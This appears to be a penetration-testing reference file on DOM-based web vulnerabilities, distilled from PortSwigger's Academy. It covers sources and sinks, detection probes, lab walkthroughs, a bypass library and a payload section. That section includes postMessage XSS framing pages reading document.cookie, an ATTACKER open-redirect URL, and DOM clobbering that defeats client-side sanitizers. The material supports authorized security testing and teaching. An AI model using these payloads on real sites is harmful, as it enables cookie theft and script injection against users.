# DOM-Based Vulnerabilities

Reference-only knowledge base distilled from the PortSwigger Web Security Academy.
This file never grants authorization for any target. Test only assets you are
explicitly authorized to test, under the program's rules.

## Sources

- Topic page: https://portswigger.net/web-security/dom-based (see Coverage:
  direct fetch returned HTTP 429 on 2026-11-14; substance recovered from
  official-page search snippets and fetched sub-pages)
- DOM clobbering lab page (exploiting DOM clobbering to enable XSS): fetched
  directly, 2026-11-14
- Controlling the web message source: https://portswigger.net/web-security/dom-based/controlling-the-web-message-source (via official-page search snippets)
- XSS cheat sheet: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet (2026 edition, read in full 2026-11-14)
- Related: xss.md in this directory (shared payload families, CSP, AngularJS)
- Date read: 2026-11-14.

## When and where to test

DOM-based vulnerabilities live entirely in client-side JavaScript: a script
reads attacker-controlled data from a **source** and passes it to a dangerous
**sink** without safe handling. The payload often never appears in the HTTP
response, so proxy-only testing misses these — inspect the live DOM and the
site's JavaScript.

**Sources** (where attacker data enters client-side code):

- `document.URL`, `document.documentURI`, `document.URLUnencoded`,
  `document.baseURI`, `location` / `location.href` / `location.search` /
  `location.hash`
- `document.cookie`
- `document.referrer`
- `window.name`
- `postMessage` event data (`event.data`)
- `localStorage` / `sessionStorage`, IndexedDB
- AJAX responses (JSON/HTML fetched by script and re-parsed, e.g. via `eval`)

**Sinks** (where data becomes dangerous), grouped by effect:

- **JavaScript injection:** `eval()`, `Function()`, `setTimeout(string)`,
  `setInterval(string)`, `setImmediate(string)`, `execCommand()`,
  `execScript()`, `range.createContextualFragment()`, `jQuery.globalEval()`
- **DOM-data manipulation:** `script.src`, `script.text`, `script.textContent`,
  `element.setAttribute()`, `element.textContent`, `element.value`,
  `element.name`, `element.target`, `element.style.cssText`,
  `document.title`, `history.pushState()` / `replaceState()`,
  `document.implementation.createHTMLDocument()`, `element.innerHTML`,
  `element.outerHTML`, `document.write()` / `document.writeln()`
- **Link/URL manipulation:** `element.href`, `element.src`, `element.action`,
  `element.formAction` — `javascript:` URLs execute on click/navigation
- **Local file-path manipulation:** `FileReader.readAsText()` and siblings
- **Denial of service:** `requestFileSystem()`, `RegExp()` (ReDoS via
  attacker-controlled patterns)
- **Ajax header/request manipulation:** `XMLHttpRequest.setRequestHeader()`,
  `open()`, `send()` — header injection via attacker data
- **Open redirection:** `window.location`, `location.href`, `location.replace()`
- **Cookie manipulation:** `document.cookie` writes that later pages trust
- **WebSocket-URL poisoning:** `new WebSocket(url)` with attacker data
- **Web-message manipulation:** `postMessage()` targets and `message` event
  handlers that trust `event.data` without an origin check

Test whenever: a page reads URL parameters/fragments in script; a page uses
`postMessage` (check for missing or weak origin checks); a page stores values
in cookies/storage and re-renders them; a page uses jQuery selectors built
from the URL; a page has global variables initialized with `||` defaults
(clobbering candidates); a page uses an HTML sanitizer client-side
(clobbering can defeat it).

## Detection probes

Ordered minimal to deep. Inert markers first; execution only after a
source→sink flow is confirmed.

1. **Source inventory.** For each page, search its JavaScript for source
   reads (`location.`, `document.cookie`, `addEventListener('message'`,
   `localStorage`, `window.name`) and sink calls (`innerHTML`, `eval`,
   `document.write`, `.href =`, `postMessage`). Map flows statically before
   probing.
2. **Unique marker in each source.** Put a unique alphanumeric string in the
   query string, fragment, cookie, `window.name` (via a framing page), and
   `postMessage` data. Search the live DOM (devtools Elements panel, not
   view-source) for the marker. A marker in the DOM proves a source→DOM
   flow; a marker in a script-accessible property proves a source→JS flow.
3. **Sink confirmation (inert).** If the marker lands in an `innerHTML` sink,
   submit an inert tag `<zzprobe123>` and check the DOM tree: is it parsed as
   an element? If it lands in a `href` sink, check the attribute value in
   the DOM. If it lands in `eval`, submit inert arithmetic (`1+1`) via the
   flow and observe whether the resulting value is `2` in a visible result.
4. **Origin-check probe (web messages).** From a cross-origin framing page,
   `postMessage` a benign unique string with target origin `'*'` and observe
   whether the page acts on it (DOM change, navigation, log). If it acts,
   the listener has no origin check (or a weak one). Then test origin-check
   bypasses (see Bypass library) only if a check exists.
5. **Clobbering probe (inert).** If page script does
   `window.<name> || <default>` or reads a global, inject an element with
   `id=<name>` (and, for property clobbering, a second element with the same
   id plus `name=<property>`). Check in the console whether the global now
   resolves to the DOM element/collection instead of the default.
6. **Sanitizer probe.** If a client-side sanitizer (DOMPurify, HTMLJanitor)
   is in use, submit markup the sanitizer should strip and check what
   survives in the DOM. Then test whether sanitizer internals (e.g. an
   `attributes` property read) can be clobbered (see test case 7).
7. **Benign execution PoC.** Only after the flow is confirmed: use
   `alert(1)`/`print()` payloads suited to the sink (event-handler tags for
   `innerHTML` — `<script>` does not execute via `innerHTML`; `javascript:`
   URLs for `href` sinks; string breakouts for `eval` sinks).
8. **Two-step flows.** Cookie manipulation and stored DOM XSS need two
   requests: first poison the cookie/storage/stored value, then load the
   page that consumes it. Always test the second step in a fresh navigation.

Expected signals: marker in the live DOM at a sink; inert tag parsed as an
element; cross-origin `postMessage` acted on; global resolving to a DOM
node; sanitizer allowing an attribute it should strip. A 200 response with
no DOM change means the flow was not reached — re-check the trigger (event,
navigation, second page load).

## Test cases

### 1. DOM XSS via web messages — Practitioner

- **Technique:** a `message` event listener with no origin check passes
  `event.data` to an `innerHTML` sink.
- **Steps:** host a framing page on another origin containing an iframe of
  the target. On load, `postMessage` an event-handler payload with target
  origin `'*'`. The listener inserts it via `innerHTML` and it executes.
  Note: `<script>` tags inserted via `innerHTML` do not execute — use an
  `<img onerror>` tag.
- **Payload (framing page):**
  `<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('<img src=blag onerror=alert(document.cookie) />','*')">`

### 2. DOM XSS via web messages and a JavaScript URL — Practitioner

- **Technique:** the listener takes `event.data` as a URL and assigns it to
  a link's `href` (or navigates to it). A `javascript:` URL executes on
  click/navigation.
- **Steps:** as in test case 1, but the message must look like a URL to pass
  the page's check: it must contain `http:` or `https:`. Append `//http:` —
  the `//` starts a JS comment, so the check passes while the `javascript:`
  scheme stays effective.
- **Payload (message body):** `javascript:alert(document.cookie)//http:`
- **Delivery:** same iframe + `postMessage(...,'*')` frame as test case 1.

### 3. DOM XSS via web messages and JSON.parse — Practitioner

- **Technique:** the listener runs `JSON.parse(event.data)` and acts on a
  `type`/`url` action object; the `load-channel` action loads the given URL
  into a created iframe.
- **Steps:** send a JSON message with `type: "load-channel"` and a
  `javascript:` URL. Nested quotes inside the message need `&quot;`
  encoding where the message is embedded in an HTML attribute context.
- **Payload (message body):**
  `{"type":"load-channel","url":"javascript:alert(document.cookie)"}`
- **Delivery:** iframe + `postMessage` as in test case 1.

### 4. DOM-based open redirection — Practitioner

- **Technique:** page script reads a `url` parameter from `location` with a
  regex and assigns the match to `window.location`.
- **Steps:** the blog "Back to Blog" link runs an `onclick` handler matching
  `/url=(https?:\/\/.+)/` over the current URL and redirects to the match
  (falling back to `/`). Supply an external URL in the parameter and click
  the link.
- **Payload (URL):** `https://TARGET/blog?url=https://ATTACKER/` — then click
  "Back to Blog".
- **Escalation note:** where the attacker controls the start of the
  redirected string, a `javascript:` URL can turn open redirection into
  script injection; test `javascript:alert(1)` in the same parameter.

### 5. DOM-based cookie manipulation — Practitioner

- **Technique:** two-step flow — a product page writes the current URL into
  a cookie; the home page renders that cookie via `innerHTML` ("Last viewed
  product").
- **Steps:** (1) load a product URL carrying an event-handler payload in a
  parameter that gets written into the cookie; (2) navigate to the home
  page, where the cookie value is inserted via `innerHTML` and executes.
  Automate with an iframe: first frame loads the poisoning URL, then (after
  a short delay) navigates to the home page.
- **Payload (in the product URL):**
  `'><img src=blag onerror=alert(document.cookie) />`
- **Delivery:** iframe sequence — poison, then load `/`.

### 6. Exploiting DOM clobbering to enable XSS — Expert

- **Technique:** inject markup that clobbers a global the page script reads
  with `||`, redirecting an avatar/image URL to a `javascript:`-equivalent
  that executes via an error handler.
- **Steps:** the page does
  `let defaultAvatar = window.defaultAvatar || {avatar: '...'}`. Inject two
  anchors with the same `id=defaultAvatar`: two same-id elements form a DOM
  collection, and the second anchor's `name="avatar"` clobbers the `avatar`
  property with its `href`. DOMPurify allows the `cid:` protocol, which does
  not URL-encode double quotes, so `&quot;` in the href decodes at runtime
  and breaks out of the attribute into an `onerror` handler. A second
  comment triggers the payload on reload (Chrome-only intended solution).
- **Payload (blog comment):**
  `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">`
- **Then:** post a second comment (any content) so the page reloads with the
  clobbered global in place.

### 7. Clobbering DOM attributes to bypass HTML filters — Expert

- **Technique:** clobber the `attributes` property that the HTMLJanitor
  sanitizer reads, so its filter loop sees `length === undefined` and allows
  every attribute — including event handlers.
- **Steps:** inject a form/input pair that clobbers `attributes`: a `<form>`
  with `id=x` containing an `<input id=attributes>`. The form element's
  named getter makes `form.attributes` resolve to the input instead of the
  NamedNodeMap. Deliver via an iframe that loads the target with fragment
  `#x` after a ~500ms delay so the form auto-focuses and the `onfocus`
  handler fires.
- **Payload (blog comment):**
  `<form id=x tabindex=0 onfocus=print()><input id=attributes>`
- **Delivery:** iframe to the post URL with `#x` fragment, delayed ~500ms.

## Bypass library

### Web-message origin checks

- **No check at all:** any origin can `postMessage(..., '*')` and the
  listener acts. Test first.
- **`indexOf` / `startsWith` / `endsWith` checks:** bypass with origins
  that contain the expected string in the checked position, e.g.
  `http://www.normal-website.com.evil.net` defeats an `indexOf`/`startsWith`
  check for the target's origin. Similarly `https://evil-normal-website.com`
  can defeat a naive `endsWith` check depending on the exact comparison.
- **Exact-match check on a spoofable value:** check whether the code compares
  `event.origin` or something weaker (e.g. `event.data` origin field, or
  `document.referrer`).
- **Sink choice after bypass:** prefer `innerHTML` sinks with `<img onerror>`
  (script tags do not run via `innerHTML`); `href` sinks with `javascript:`
  URLs; `eval`/`Function` sinks with string payloads.

### DOM clobbering gadgets

- **Basic pattern:** any script of the form
  `window.<name> || <default>` or a bare global read `<name>` is clobberable
  by an element with `id="<name>"` (named elements become window properties).
- **Property clobbering:** two elements with the same `id` form an
  `HTMLCollection`; an element with `name="<property>"` inside that
  collection clobbers the property (test case 6: `avatar` via the second
  anchor's `name` + `href`).
- **Three-level clobbering via form:** `<form id=x name=y><input id=z></form>`
  clobbers `window.x`, `window.x.y`, and deeper paths through the form's
  named-element getters — the classic gadget for reaching nested config
  objects (PortSwigger Research, 2020).
- **Sanitizer clobbering:** clobber properties the sanitizer itself reads
  (`attributes`, `children`, `nodeType` paths) so its filtering logic
  misbehaves (test case 7).
- **`cid:` protocol quote smuggling:** DOMPurify allows `cid:` URLs and does
  not URL-encode double quotes in them, so `&quot;` survives sanitization
  and decodes to a real quote at runtime (test case 6).
- **Service-worker clobbering variant:** injecting `<html>`/`<body>`
  elements with chosen ids can clobber the results of
  `document.getElementById()` / `querySelector()` in pages that later
  register or message a service worker (PortSwigger Research, 2022).
- **Delivery notes:** clobbering payloads usually need a second load (the
  clobbered global must exist before the vulnerable script runs) and often
  need a fragment + focus trick to fire the handler (test case 7).

### Sink-specific bypasses

- **`innerHTML`:** never `<script>`; use `<img onerror>`, `<svg onload>`,
  `<details open ontoggle>`, `<body onresize>`, or custom tags with
  `autofocus` + `onfocus`.
- **`document.write`:** markup is parsed as HTML; close enclosing elements
  first (`</select>`, `</textarea>`, `</title>`) when the sink sits inside
  one.
- **`eval` / `Function`:** server-side escaping of quotes can be defeated
  with a self-escaping backslash (see xss.md test case 12); JSON responses
  re-parsed by `eval` are a prime target.
- **jQuery `$()` selector sink:** strings starting with `<` are parsed as
  HTML; `location.hash` reaching `$()` is directly exploitable.
- **`href`/`src`/`action` sinks:** `javascript:` URLs (see xss.md bypass
  library for entity/control-character variants); append `//http:` where a
  URL check requires `http:`/`https:`.
- **`location` sinks:** open redirection (test case 4); `javascript:` URLs
  where the attacker controls the string start.
- **Cookie sinks:** poison-then-render two-step flows (test case 5); check
  every page that renders cookie values.

## Payloads

### Web messages (framing page)

```html
<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('<img src=blag onerror=alert(document.cookie) />','*')">
<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('javascript:alert(document.cookie)//http:','*')">
<iframe src="https://TARGET/" onload="this.contentWindow.postMessage('{\"type\":\"load-channel\",\"url\":\"javascript:alert(document.cookie)\"}','*')">
```

### Open redirection

```
https://TARGET/blog?url=https://ATTACKER/
https://TARGET/blog?url=javascript:alert(1)
```

### Cookie manipulation

```
'><img src=blag onerror=alert(document.cookie) />
```

### DOM clobbering

```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">
<form id=x tabindex=0 onfocus=print()><input id=attributes>
<form id=x name=y><input id=z></form>
```

### Sink probes (inert then live)

```
zzdomprobe123
<zzdomprobe123>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

## Impact notes

DOM-based vulnerabilities prove attacker-controlled data reaches a dangerous
client-side sink:

- **DOM XSS:** full script execution in the victim's origin — same impact
  as reflected/stored XSS (session actions, data theft, CSRF-defense
  bypass). Stored DOM XSS and `postMessage` XSS need no server-side
  reflection and survive server-side output encoding.
- **DOM open redirection:** phishing via trusted-domain links; escalation
  to script injection where `javascript:` URLs are accepted.
- **DOM cookie manipulation:** stored-effect XSS without any server-side
  storage — the cookie is the persistence layer.
- **DOM clobbering:** bypasses client-side sanitizers and hijacks
  application logic (config objects, avatar URLs, filter internals),
  turning otherwise-safe pages into XSS.
- **WebSocket-URL poisoning / Ajax header manipulation:** request smuggling
  into attacker infrastructure or header injection from client data.
- **Web-message trust failures:** any site can drive the victim page's
  privileged actions if the listener trusts `event.data` without an origin
  check.

## Safe-testing notes

- Inert markers first; confirm the source→sink flow in the live DOM before
  any execution attempt.
- `postMessage` probes: use your own framing pages on origins you control,
  targeting only authorized targets.
- Clobbering payloads go into your own test content (comments, profiles)
  on authorized targets; clean up after testing.
- Cookie-poisoning tests use your own browser and your own test account.
- No real credential theft, no mass exploitation, own test accounts only.
- A DOM finding must be reproducible from a clean browser state (fresh
  profile, no extensions interfering) before it is reported.

## Coverage

- Labs enumerated: 7 (Practitioner 5, Expert 2) — all 7 have a numbered
  test case above, matching the official lab list.
- Pages fetched directly (2026-11-14): DOM-clobbering lab page; XSS cheat
  sheet (full); XSS main page; CSP page; AngularJS/CSTI page (see xss.md).
- Gaps (recorded, not invented): the DOM-based main topic page
  (https://portswigger.net/web-security/dom-based) returned HTTP 429
  (upstream rate limit) and was not fetched directly; the source/sink
  catalogue above is drawn from official sub-page search snippets and the
  fetched lab pages. The "controlling the web message source" page and the
  DOM-clobbering main page were likewise covered via official-page search
  snippets, not direct fetches. The all-labs page's lists did not render
  (JS-driven); the count of 7 was verified against the official all-topics
  listing. No newer DOM labs beyond the 7 listed surfaced in searches
  conducted 2026-11-14.
